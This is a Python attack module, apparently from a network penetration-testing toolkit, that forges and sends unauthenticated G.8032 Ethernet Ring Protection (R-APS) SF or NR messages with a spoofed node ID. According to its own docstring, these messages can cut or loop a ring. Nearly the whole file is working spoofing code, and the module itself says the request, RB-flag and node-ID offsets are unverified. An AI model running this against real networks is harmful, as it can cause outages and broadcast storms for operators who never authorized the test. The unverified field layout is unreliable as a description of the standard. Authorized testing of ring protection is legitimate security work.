"""G.8032 ERPS control spoofing: send R-APS messages that signal a ring failure or a block.

ITU-T G.8032 (Ethernet Ring Protection Switching) protects a ring. Ring nodes exchange Ring
Automatic Protection Switching (R-APS) messages to coordinate blocking and unblocking. R-APS messages
carry no authentication. A node that accepts a forged R-APS (SF) message unblocks its protected
ports, and a forged R-APS (NR) message from a node that is not the ring's RPL owner can keep or
change the block. Either can cut or loop the ring.

This module sends R-APS messages from the operator's port. The operator picks the ring ID, the
request (SF or NR), the RB flag, the node ID and the MEL. The module does not join the ring, does
not run the protection state machine, and does not check whether any node accepts the message. The
effect is seen on the ring nodes: their protection state, blocked ports and FDB flushes.

Frame layout: Ethernet II to 01:19:A7:00:00:<ring ID>, EtherType 0x8902 (the Y.1731 OAM EtherType).
The R-APS PDU is an ETH OAM PDU: MEL (3 bits) and version 0 (5 bits), OpCode 40 (R-APS), flags 0,
first TLV offset 32, then 32 octets of R-APS specific information, then the end TLV.

Verified from sources: the R-APS destination 01:19:A7:00:00:<ring ID>, ring ID 1 to 239; OpCode 40;
the 4-octet header and the 32-octet R-APS specific information; Request/State SF = 1011 and NR = 0000.

NOT verified against the standard text: the bit positions of the request and of the RB flag inside
octet 1 (the module places the request in the high nibble and RB at 0x08), and the placement of the
node ID at octets 2 to 7 of the R-APS specific information. These are marked where they are used.
They must be checked against a copy of G.8032 before any result is claimed for them.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_OAM = 0x8902
OAM_VERSION = 0
OPCODE_RAPS = 40
FLAGS = 0
FIRST_TLV_OFFSET = 32
RAPS_INFO_LENGTH = 32
END_TLV = 0x00
MAX_RING_ID = 239
MAX_MD_LEVEL = 7
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0

# Request/State codes from the G.8032 overview (verified: SF = 1011, NR = 0000).
REQUEST_CODES = {"SF": 0b1011, "NR": 0b0000}
# Bit position of the RB flag in octet 1: NOT verified, see module docstring.
RB_BIT = 0x08
# Node ID placement: octets 2 to 7 of the R-APS specific information. NOT verified.
NODE_ID_OFFSET = 1  # index within the 32-octet field
NODE_ID_LENGTH = 6


@dataclass(frozen=True)
class RapsConfig:
    iface: str                        # operator interface, a port of the ring under test
    ring_id: int                      # ring ID, 1 to 239 (sets the destination 01:19:A7:00:00:<ring ID>)
    request: str = "SF"               # "SF" (signal fail) or "NR" (no request)
    rb: bool = False                  # set the RB flag (RPL blocked), only meaningful with NR
    node_id: str = ""                 # node ID to claim; empty = this interface's MAC
    md_level: int = 7                 # MEL of the R-APS PDU, 0 to 7
    source_mac: str = ""              # Ethernet source; empty = this interface's MAC
    count: int = 3                    # R-APS messages to send
    interval: float = 1.0             # seconds between messages
    dry_run: bool = False             # build messages but do not send them

    def __post_init__(self) -> None:
        if not 1 <= self.ring_id <= MAX_RING_ID:
            raise ValueError(f"The ring ID must be between 1 and {MAX_RING_ID}.")
        if self.request not in REQUEST_CODES:
            raise ValueError("The request must be SF or NR.")
        if self.rb and self.request != "NR":
            raise ValueError("The RB flag is only used with the NR request.")
        if not 0 <= self.md_level <= MAX_MD_LEVEL:
            raise ValueError(f"The MEL must be between 0 and {MAX_MD_LEVEL}.")
        if self.node_id:
            normalize_unicast_mac(self.node_id)
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class RapsStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def ring_destination(ring_id: int) -> str:
    """R-APS destination MAC for a ring ID: 01:19:A7:00:00:<ring ID>."""
    if not 1 <= ring_id <= MAX_RING_ID:
        raise ValueError(f"The ring ID must be between 1 and {MAX_RING_ID}.")
    return f"01:19:a7:00:00:{ring_id:02x}"


def build_raps_info(request: str, rb: bool, node_id: bytes) -> bytes:
    """32-octet R-APS specific information. Octet 1 holds the request and RB flag; node ID follows."""
    first = (REQUEST_CODES[request] << 4) | (RB_BIT if rb else 0)
    field = bytearray(RAPS_INFO_LENGTH)
    field[0] = first
    field[NODE_ID_OFFSET : NODE_ID_OFFSET + NODE_ID_LENGTH] = node_id[:NODE_ID_LENGTH].ljust(NODE_ID_LENGTH, b"\x00")
    return bytes(field)


def build_raps_pdu(md_level: int, request: str, rb: bool, node_id: bytes) -> bytes:
    """R-APS PDU from the MEL byte to the end TLV: 4-octet header, 32 octets of information, end TLV."""
    header = bytes([(md_level << 5) | OAM_VERSION, OPCODE_RAPS, FLAGS, FIRST_TLV_OFFSET])
    return header + build_raps_info(request, rb, node_id) + bytes([END_TLV])


def build_raps_frame(source_mac: str, ring_id: int, md_level: int, request: str, rb: bool, node_id: str) -> Packet:
    """Ethernet II frame carrying an R-APS PDU, from `source_mac`, to the ring's R-APS address."""
    node = bytes.fromhex(normalize_unicast_mac(node_id).replace(":", ""))
    return (
        Ether(src=normalize_unicast_mac(source_mac), dst=ring_destination(ring_id), type=ETHERTYPE_OAM)
        / Raw(load=build_raps_pdu(md_level, request, rb, node))
    )


def run_g8032_raps(
    config: RapsConfig,
    stop_event: threading.Event,
    on_progress: Callable[[RapsStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> RapsStats:
    """Send `count` R-APS messages for the configured ring, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    node = config.node_id or mac
    label = "R-APS (SF)" if config.request == "SF" else ("R-APS (NR, RB)" if config.rb else "R-APS (NR)")

    if config.dry_run:
        stats = RapsStats(
            source_mac=mac,
            status=f"Dry run: would send {config.count} {label} message(s) for ring {config.ring_id} as node {node}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    stats = RapsStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(
            build_raps_frame(mac, config.ring_id, config.md_level, config.request, config.rb, node),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} {label} message(s) for ring {config.ring_id}. Check the ring nodes' protection "
        "state, blocked ports and FDB flush logs."
    )
    on_progress(replace(stats))
    return stats
